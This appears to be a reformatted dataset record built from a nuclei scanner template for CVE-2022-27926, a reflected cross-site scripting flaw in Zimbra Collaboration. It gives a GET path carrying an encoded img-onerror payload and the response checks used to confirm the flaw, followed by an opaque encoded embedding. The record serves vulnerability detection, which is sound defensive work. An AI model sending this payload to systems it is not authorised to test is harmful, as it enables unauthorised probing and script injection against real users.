# Slot: aff52d3acfa745fe
## Domain
security/nuclei/medium

## Invariant
Zimbra Collaboration (ZCS) - Cross Site Scripting

## Context
tags: cve, cve2022, zimbra, xss, kev, vkev, vuln
cwe: CWE-79
provenance: nuclei-templates/http/cves/2022/CVE-2022-27926.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/public/error.jsp?errCode=%22%3E%3Cimg%20src=x%20onerror=alert(document.domain)%3E']

## Gate
- word part=body values=['<img src=x onerror=alert(document.domain)>Title???'] cond=or
- word part=header values=['text/html'] cond=or
- status part=body values=[200] cond=or

## Embedding
4vr79Qvw+gf3Bw/yDQ4F/fgMAwkABgvp7ggA8gXEBPoDEP0E+P8CDhQK7An08P34/wIJ/PwP9AETAPMJAgPEEhMI/+b1BP4E/BUKBgvu/+Hq8Pz0CxYDFh4C9fkn/+P7Gfn2f/wI9O0F+/DnFQkM+g7m+fcABxH7CPkZAA4N9yT6BQMSDgnyEgT7CvcMBgLx/xfrAfvxAxPsB/kBCvX5F/n7/kgO0QoYAO4B8wLzAfr1HgAO/AfdFwMD8P0E+vTt9xYMB/MFCdkjIfQV8fcD/AAL9AQK9uYF8SIMEPAA8osB/Qj3/A/5+f0bDurP+AUZ3Pr+/fAB9xEBKAYI8wEPDNgQCw8PCQX18vfdFvn19gv0BwT4Ff8J6/L89hX44ukJ+hX/I/wBHvQEDQ3x//wQAf0CCQsMBQ4N6f7nBgUj/KEC/A3yAx/Z5xEHAfn5BR8m9gkC+wA9DQHy8A8KB/YFEATzDPMBCf7oAvD3AvYA+QnsAPbpAAkLCe30AgoBCQjs

## Metadata
- source: marked
- severity: medium
